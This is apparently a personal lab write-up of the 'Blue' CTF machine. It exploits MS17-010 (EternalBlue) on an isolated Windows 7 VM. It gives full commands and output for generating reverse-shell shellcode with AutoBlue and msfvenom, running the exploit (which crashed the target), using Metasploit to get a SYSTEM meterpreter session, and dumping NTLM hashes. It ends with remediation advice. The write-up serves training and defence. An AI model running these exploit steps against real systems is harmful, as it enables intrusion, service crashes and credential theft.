# Blue (Windows 7 / EternalBlue) — Penetration Test & CTF Write-up

**Kill Chain:** `Host Discovery` ➔ `Scanning & Enumeration` ➔ `Manual Exploitation (AutoBlue)` ➔ `Metasploit Verification` ➔ `NT AUTHORITY\SYSTEM`

**Executive Summary:** Blue is a classic Windows exploitation lab centered around **MS17-010 (EternalBlue)**, the notorious SMBv1 remote code execution vulnerability. By enumerating open SMB services on an unpatched Windows 7 Ultimate SP1 host, troubleshooting Python environment restrictions and kernel crashes (BSOD), and executing both a manual `AutoBlue-MS17-010` exploit chain and Metasploit's `ms17_010_eternalblue`, full `NT AUTHORITY\SYSTEM` access was achieved in **1 hour and 52 minutes**.

---

## Contents
- [Target Metadata](https://github.com/Shuboy18/CTF/tree/main/local-labs/blue#target-metadata)
- [1. Intro and Attack Surface](https://github.com/Shuboy18/CTF/tree/main/local-labs/blue#1-intro-and-attack-surface)
- [2. Footprinting and Host Discovery](https://github.com/Shuboy18/CTF/tree/main/local-labs/blue#2-footprinting-and-host-discovery)
- [3. Scanning and Enumeration](https://github.com/Shuboy18/CTF/tree/main/local-labs/blue#3-scanning-and-enumeration)
- [4. Exploitation — Method 1: Manual (`AutoBlue-MS17-010`)](https://github.com/Shuboy18/CTF/tree/main/local-labs/blue#4-exploitation--method-1-manual-autoblue-ms17-010)
- [5. Exploitation — Method 2: Metasploit (`ms17_010_eternalblue`)](https://github.com/Shuboy18/CTF/tree/main/local-labs/blue#5-exploitation--method-2-metasploit-ms17_010_eternalblue)
- [6. Rabbit Holes, Errors, and Frustrations](https://github.com/Shuboy18/CTF/tree/main/local-labs/blue#6-rabbit-holes-errors-and-frustrations)
- [7. Post-Exploitation and Proof](https://github.com/Shuboy18/CTF/tree/main/local-labs/blue#7-post-exploitation-and-proof)
- [8. Remediation](https://github.com/Shuboy18/CTF/tree/main/local-labs/blue#8-remediation)
- [9. Learnings and Takeaways](https://github.com/Shuboy18/CTF/tree/main/local-labs/blue#9-learnings-and-takeaways)

---

## Target Metadata

| Field | Details |
| :--- | :--- |
| **Platform** | Isolated VMware Lab (NAT Network) |
| **Target IP** | `192.168.140.131` |
| **Attacker IP** | `192.168.140.130` |
| **Operating System** | Windows 7 Ultimate 7601 Service Pack 1 (x64) |
| **Difficulty** | Beginner / Intermediate |
| **Time Spent** | `1h 52m` |
| **Key Skills** | `nmap` (NSE scripts), `SMBv1`, `venv` (PEP 668), `msfvenom`, `EternalBlue`, `hashdump` |
| **Status** | **Pwned** (`NT AUTHORITY\SYSTEM` via 2 Methods) |

---

## 1. Intro and Attack Surface

Hello everyone! I am **Shuboy**, and today we are tackling **Blue**—a famous machine built around one of the most infamous vulnerabilities in cybersecurity history: **MS17-010 (EternalBlue)**.

Just like my Kioptrix write-up, I'm keeping screenshots minimal and letting clean, color-highlighted terminal outputs do the talking. More importantly, I'll walk you through **how I think**, the walls I hit (including crashing the target into a literal Blue Screen of Death!), and how trial and error got me to `SYSTEM` in **1 hour and 52 minutes**.

- **Setup:** Booted both Kali Linux and the Blue VM, configured on the same VMware **NAT network**.
- **Objective:** Discover the target, enumerate SMB, and gain `NT AUTHORITY\SYSTEM` access using both manual exploitation and Metasploit.
- **Scope:** Isolated lab network only; no external or unauthorized targets.

---

## 2. Footprinting and Host Discovery

Previously, I used `arp-scan` to find my target. Today, let's do the same thing using **Nmap**. First, I checked my own Kali IP and subnet with `ip a`:

```bash
┌──(hacker㉿kali)-[~]
└─$ ip a
2: eth0: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc fq_codel state UP group default qlen 1000
    link/ether 00:0c:29:46:74:3e brd ff:ff:ff:ff:ff:ff
    inet 192.168.140.130/24 brd 192.168.140.255 scope global dynamic noprefixroute eth0
```

My Kali IP is `192.168.140.130/24`. Now I can run a ping sweep (`nmap -sn`) across the entire `/24` subnet to see every live host:

```bash
┌──(hacker㉿kali)-[~]
└─$ nmap -sn 192.168.140.130/24
Starting Nmap 7.993 ( https://nmap.org )
Nmap scan report for 192.168.140.1
MAC Address: 00:50:56:C0:00:08 (VMware)
Nmap scan report for 192.168.140.2
MAC Address: 00:50:56:EA:BD:F0 (VMware)
Nmap scan report for 192.168.140.131
Host is up (0.0010s latency).
MAC Address: 00:0C:29:AF:2E:9C (VMware)
Nmap scan report for 192.168.140.254
MAC Address: 00:50:56:E1:E3:71 (VMware)
Nmap scan report for 192.168.140.130
Host is up.
Nmap done: 256 IP addresses (5 hosts up) scanned in 3.07 seconds
```

Just like before, `.1`, `.2`, and `.254` are VMware's virtual host adapter, gateway, and DHCP server—which means **`192.168.140.131`** is our target!

---

## 3. Scanning and Enumeration

### Full Port & Service Scan (`nmap`)
Next, I ran a full TCP scan against `192.168.140.131`:
- `-sC`: Runs Nmap's default safe NSE scripts.
- `-sV`: Probes open ports to determine service/version banners.
- `-O`: Attempts OS detection.
- `-p-`: Scans all 65,535 TCP ports.

> **Vulnerable / high-risk findings are highlighted in red below:**

```diff
┌──(hacker㉿kali)-[~]
└─$ nmap -sC -sV -O -p- 192.168.140.131
Nmap scan report for 192.168.140.131
Host is up (0.00096s latency).
Not shown: 65527 closed tcp ports (reset)
PORT      STATE SERVICE      VERSION
135/tcp   open  msrpc        Microsoft Windows RPC
- 139/tcp   open  netbios-ssn  Microsoft Windows netbios-ssn
- 445/tcp   open  microsoft-ds Windows 7 Ultimate 7601 Service Pack 1 microsoft-ds (workgroup: WORKGROUP)
49152/tcp open  msrpc        Microsoft Windows RPC
49153/tcp open  msrpc        Microsoft Windows RPC
49154/tcp open  msrpc        Microsoft Windows RPC
49155/tcp open  msrpc        Microsoft Windows RPC
49156/tcp open  msrpc        Microsoft Windows RPC
MAC Address: 00:0C:29:AF:2E:9C (VMware)

Host script results:
| smb-os-discovery:
- |   OS: Windows 7 Ultimate 7601 Service Pack 1 (Windows 7 Ultimate 6.1)
|   Computer name: WIN-845Q99OO4PP
|   Workgroup: WORKGROUP\x00
| smb-security-mode:
|   account_used: guest
|   authentication_level: user
- |_  message_signing: disabled (dangerous, but default)
| smb2-security-mode:
|   2.1:
- |_    Message signing enabled but not required
```

Seeing **Windows 7 Ultimate 7601 SP1** with **Port 445 (`microsoft-ds`)** open and **message signing disabled/not required** immediately sets off alarm bells. Whenever I see an older Windows box with SMB exposed, I enumerate SMB protocols and vulnerabilities right away.

### Targeted SMB Enumeration (`smb-protocols` & `smb-vuln*`)
First, I checked which SMB dialects and security modes are supported:

```diff
┌──(hacker㉿kali)-[~]
└─$ nmap -p 445 --script smb-protocols,smb2-security-mode 192.168.140.131
PORT    STATE SERVICE
445/tcp open  microsoft-ds

Host script results:
| smb2-security-mode:
|   2.1:
- |_    Message signing enabled but not required
| smb-protocols:
|   dialects:
- |     NT LM 0.12 (SMBv1) [dangerous, but default]
|     2.0.2
|_    2.1
```

**SMBv1 (`NT LM 0.12`) is enabled and flagged as `[dangerous, but default]`!** Let's run Nmap's `smb-vuln*` scripts to check for known SMB CVEs:

```diff
┌──(hacker㉿kali)-[~]
└─$ nmap -p 445 --script smb-vuln* 192.168.140.131
PORT    STATE SERVICE
445/tcp open  microsoft-ds

Host script results:
|_smb-vuln-ms10-061: NT_STATUS_OBJECT_NAME_NOT_FOUND
| smb-vuln-ms17-010:
- |   VULNERABLE:
- |   Remote Code Execution vulnerability in Microsoft SMBv1 servers (ms17-010)
- |     State: VULNERABLE
- |     IDs:  CVE:CVE-2017-0143
- |     Risk factor: HIGH
|       A critical remote code execution vulnerability exists in Microsoft SMBv1
|        servers (ms17-010).
|     Disclosure date: 2017-03-14
|     References:
|       https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2017-0143
|_smb-vuln-ms10-054: false
```

Bingo! The target is **VULNERABLE to `MS17-010` (`CVE-2017-0143`) — EternalBlue!**

---

## 4. Exploitation — Method 1: Manual (`AutoBlue-MS17-010`)

Before using Metasploit's automated module, I wanted to exploit this **manually**. Searching Google for `MS17-010` exploits gives tons of results, so I looked for a well-documented repo with high GitHub stars and found **[3ndG4me/AutoBlue-MS17-010](https://github.com/3ndG4me/AutoBlue-MS17-010)**.

### Step 1: Clone & Set Up a Virtual Environment
I really like **command chaining (`&&`)**—it saves time and ensures each command only runs if the previous one succeeded:

```bash
┌──(hacker㉿kali)-[~/Desktop]
└─$ mkdir blue && cd blue && git clone https://github.com/3ndG4me/AutoBlue-MS17-010.git
┌──(hacker㉿kali)-[~/Desktop/blue]
└─$ cd AutoBlue-MS17-010/
```

Next, create and activate the Python `venv`, then install `impacket` and the other requirements:

```bash
┌──(hacker㉿kali)-[~/Desktop/blue/AutoBlue-MS17-010]
└─$ python3 -m venv venv && source venv/bin/activate
┌──(venv)(hacker㉿kali)-[~/Desktop/blue/AutoBlue-MS17-010]
└─$ pip install -r requirements.txt
...
Successfully installed ... cryptography-51.0.1 pyOpenSSL-26.5.1 impacket-0.13.1 ...
```

### Step 2: Compile & Merge Shellcode (`shell_prep.sh`)
Inside `shellcode/`, `shell_prep.sh` compiles the x64/x86 kernel shellcode, generates `msfvenom` reverse TCP payloads (staged regular `cmd` shell on `4444` for x64 and `9999` for x86), and merges them into `sc_all.bin`:

```bash
┌──(venv)(hacker㉿kali)-[~/Desktop/blue/AutoBlue-MS17-010]
└─$ cd shellcode/ && ./shell_prep.sh
Eternal Blue Windows Shellcode Compiler
Compiling x64 kernel shellcode
Compiling x86 kernel shellcode
kernel shellcode compiled, would you like to auto generate a reverse shell with msfvenom? (Y/n) Y
LHOST for reverse connection: 192.168.140.130
LPORT you want x64 to listen on: 4444
LPORT you want x86 to listen on: 9999
Type 0 to generate a meterpreter shell or 1 to generate a regular cmd shell: 1
Type 0 to generate a staged payload or 1 to generate a stageless payload: 0
Generating x64 cmd shell (staged)... Saved as: sc_x64_msf.bin
Generating x86 cmd shell (staged)... Saved as: sc_x86_msf.bin
MERGING SHELLCODE WOOOO!!!
DONE
```

### Step 3: Start the Listener (`listener_prep.sh`)
Back in the exploit root folder, `listener_prep.sh` automatically builds a Metasploit resource script (`config.rc`) and starts background `multi/handler` listeners on both ports `4444` (x64) and `9999` (x86):

```bash
┌──(hacker㉿kali)-[~/Desktop/blue/AutoBlue-MS17-010]
└─$ ./listener_prep.sh
LHOST for reverse connection: 192.168.140.130
LPORT for x64 reverse connection: 4444
LPORT for x86 reverse connection: 9999
Enter 0 for meterpreter shell or 1 for regular cmd shell: 1
Type 0 if this is a staged payload or 1 if it is for a stageless payload: 0
Starting listener (staged)...

[*] Started reverse TCP handler on 192.168.140.130:4444
[*] Started reverse TCP handler on 192.168.140.130:9999
msf exploit(multi/handler) >
```

### Step 4: Fire the Exploit (and Crash!)
In a **new terminal**, activate `venv` again and run `eternalblue_exploit7.py` against `192.168.140.131` with our merged `shellcode/sc_all.bin`:

```bash
┌──(hacker㉿kali)-[~/Desktop/blue/AutoBlue-MS17-010]
└─$ source venv/bin/activate
┌──(venv)(hacker㉿kali)-[~/Desktop/blue/AutoBlue-MS17-010]
└─$ python eternalblue_exploit7.py 192.168.140.131 shellcode/sc_all.bin
shellcode size: 2308
numGroomConn: 13
Target OS: Windows 7 Ultimate 7601 Service Pack 1
SMB1 session setup allocate nonpaged pool success
SMB1 session setup allocate nonpaged pool success
good response status: INVALID_PARAMETER
```

Instead of catching a reverse shell, look at what happened to the target machine:

<img width="1247" height="732" alt="Crashed" src="https://github.com/user-attachments/assets/e73f3e83-94c1-4dce-9eeb-ece608604115" />

**This is NOT good—it crashed the entire machine and didn't work!** Why did it happen? EternalBlue operates directly inside **Windows kernel non-paged pool memory**. It tries to groom memory allocations (`numGroomConn: 13`) and overwrite a specific kernel structure with our shellcode. If the memory layout shifts slightly, the timing is off, or the wrong kernel offset is hit, Windows immediately panics and throws a **Blue Screen of Death (`DRIVER_IRQL_NOT_LESS_OR_EQUAL` — `STOP: 0x000000D1`)** instead of spawning a shell.

> **Crucial Lesson:** This is exactly why you never blindly fire kernel exploits in a real-world engagement. Imagine if that machine were a hospital server managing patient equipment—crashing it with a BSOD would be catastrophic. Always be responsible and sensible while attacking!

Once done testing the manual script, I exited the virtual environment cleanly with `deactivate` and moved on to Method 2.

---

## 5. Exploitation — Method 2: Metasploit (`ms17_010_eternalblue`)

Now let's verify the second method using Metasploit. First, launch `msfconsole` and search for `ms17_010`:

```bash
┌──(hacker㉿kali)-[~/Desktop/blue]
└─$ msfconsole
msf > search ms17_010

Matching Modules
================
   #   Name                                      Disclosure Date  Rank     Check  Description
   -   ----                                      ---------------  ----     -----  -----------
   0   exploit/windows/smb/ms17_010_eternalblue  2017-03-14       average  Yes    MS17-010 EternalBlue SMB Remote Windows Kernel Pool Corruption
   10  exploit/windows/smb/ms17_010_psexec       2017-03-14       normal   Yes    MS17-010 EternalRomance/EternalSynergy/EternalChampion SMB RCE
   24  auxiliary/scanner/smb/smb_ms17_010        .                normal   Yes    MS17-010 SMB RCE Detection
```

### Why I Picked Exploit `0` (`ms17_010_eternalblue`)
I chose **`exploit/windows/smb/ms17_010_eternalblue`** (`use 0`) because it exploits the kernel pool corruption unauthenticated (unlike `ms17_010_psexec`, which typically relies on named pipes/credentials), automatically runs `VERIFY_ARCH` and `VERIFY_TARGET` safety checks to avoid crashing the wrong OS, and defaults to a 64-bit `meterpreter` reverse shell.

### Configure and Run
```bash
msf > use 0
msf exploit(windows/smb/ms17_010_eternalblue) > set RHOSTS 192.168.140.131
msf exploit(windows/smb/ms17_010_eternalblue) > set LHOST eth0
msf exploit(windows/smb/ms17_010_eternalblue) > set payload windows/x64/meterpreter/reverse_tcp
msf exploit(windows/smb/ms17_010_eternalblue) > exploit

[*] Started reverse TCP handler on 192.168.140.130:4444
[+] 192.168.140.131:445   - Host is likely VULNERABLE to MS17-010! - Windows 7 Ultimate 7601 Service Pack 1 x64 (64-bit)
[+] 192.168.140.131:445 - Connection established for exploitation.
[*] 192.168.140.131:445 - Trying exploit with 12 Groom Allocations.
[+] 192.168.140.131:445 - ETERNALBLUE overwrite completed successfully (0xC000000D)!
[*] Sending stage (262335 bytes) to 192.168.140.131
[*] Meterpreter session 1 opened (192.168.140.130:4444 -> 192.168.140.131:49158)
[+] 192.168.140.131:445 - =-=-=-=-=-=-=-=-=-=-=-=-=-WIN-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=
```

---

## 6. Rabbit Holes, Errors, and Frustrations

This box took plenty of trial and error before I finally landed a stable `SYSTEM` shell:

1. **Kali's `PEP 668` Python Block:** Running `pip install -r requirements.txt` directly threw `error: externally-managed-environment`. Modern Kali protects its system Python from global `pip` installs, so I had to set up an isolated `venv` before `AutoBlue-MS17-010` would even run.
2. **Noisy Listener Output:** `listener_prep.sh` threw raw terminal escape sequences (`^[[A` / `^[[B`) while starting `postgresql` and `msfconsole`, making it feel like the script hung for a few seconds before the handlers came up.
3. **The Manual Exploit BSOD:** Firing `eternalblue_exploit7.py` looked promising (`SMB1 session setup allocate nonpaged pool success`), but it still blue-screened the Windows 7 target (`0x000000D1`) with zero shell—forcing a VM reboot and a pivot to Metasploit's safer `VERIFY_ARCH` / `VERIFY_TARGET` implementation.

---

## 7. Post-Exploitation and Proof

Because EternalBlue executes directly in kernel space, we land immediately as **`NT AUTHORITY\SYSTEM`**—no privilege escalation needed!

```bash
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM

meterpreter > hashdump
Administrator:500:aad3b435b51404eeaad3b435b51404ee:58f5081696f366cdc72491a2c4996bd5:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
HomeGroupUser$:1002:aad3b435b51404eeaad3b435b51404ee:f580a1940b1f6759fbdd9f5c482ccdbb:::
user:1000:aad3b435b51404eeaad3b435b51404ee:2b576acbe6bcfda7294d6bd18041b8fe:::
```

Dropping into a Windows `shell` and verifying access to `C:\Users\Administrator`:

```cmd
meterpreter > shell
Microsoft Windows [Version 6.1.7601]
C:\Windows\system32>cd C:\Users
C:\Users>dir
...
12/29/2026  07:48 AM    <DIR>          Administrator
04/12/2011  03:28 AM    <DIR>          Public
07/20/2021  08:10 AM    <DIR>          user

C:\Users>cd Administrator && dir
...
07/20/2021  08:22 AM    <DIR>          Desktop
07/20/2021  08:22 AM    <DIR>          Documents
07/20/2021  08:22 AM    <DIR>          Downloads
```

| Proof / Artifact | Result |
| :--- | :--- |
| **Privilege Level** | `NT AUTHORITY\SYSTEM` (`getuid`) |
| **SAM Hashes** | Extracted NTLM hashes for `Administrator` (`500`) and `user` (`1000`) |
| **Filesystem Access** | Full access to `C:\Users\Administrator` |

---

## 8. Remediation

- **Patch & Upgrade:** Apply Microsoft Security Bulletin **MS17-010** (`KB4012212` / `KB4012215`) and migrate off end-of-life **Windows 7** to a supported Windows release.
- **Disable SMBv1 Completely:** Remove/disable SMBv1 (`Set-SmbServerConfiguration -EnableSMB1Protocol $false`) and enforce **SMBv3** with encryption.
- **Enforce SMB Signing:** Enable and *require* SMB message signing across all Windows hosts to prevent tampering and relay attacks.
- **Network Segmentation & Firewalling:** Block port `445/TCP` and `139/TCP` at network boundaries and restrict internal SMB access to only authorized hosts.
- **Detection Signal:** Monitor for unexpected SMBv1 traffic, kernel crash dumps (`STOP: 0x000000D1`), suspicious `cmd.exe` / `powershell.exe` child processes spawned under `NT AUTHORITY\SYSTEM` or `lsass.exe` memory access (`hashdump`).

---

## 9. Learnings and Takeaways

- **Kernel Exploits Are a Double-Edged Sword:** Unlike web or app-level bugs, an exploit like EternalBlue directly manipulates kernel memory. One misaligned pool allocation doesn't just fail—it **BSODs the entire host**. In production (especially healthcare, finance, or ICS), recklessly firing it can cause real-world harm.
- **Why Metasploit Beat the Manual Script Here:** `AutoBlue` gave me great insight into how shellcode compilation and `msfvenom` staging work under the hood, but Metasploit's `ms17_010_eternalblue` includes built-in `VERIFY_ARCH` and `VERIFY_TARGET` checks plus cleaner pool grooming—making it far more reliable against Windows 7 x64.
- **Work *With* `PEP 668`, Not Against It:** Instead of forcing `--break-system-packages`, spinning up a `python3 -m venv venv` keeps your Kali machine stable and your exploit dependencies clean.
- **Speed Up Setup with Command Chaining:** Using `&&` (like `mkdir blue && cd blue && git clone ...`) keeps your workflow fast and automatically halts if any step fails.
- **Embrace the Trial-and-Error (`1h 52m`):** Between broken `pip` installs, shellcode prep, and recovering from a crashed VM, hitting walls is normal. Every failed run narrows down what went wrong and gets you closer to `NT AUTHORITY\SYSTEM`.

**Thank you for reading this! Happy Hacking — Shuboy signing off.**

---
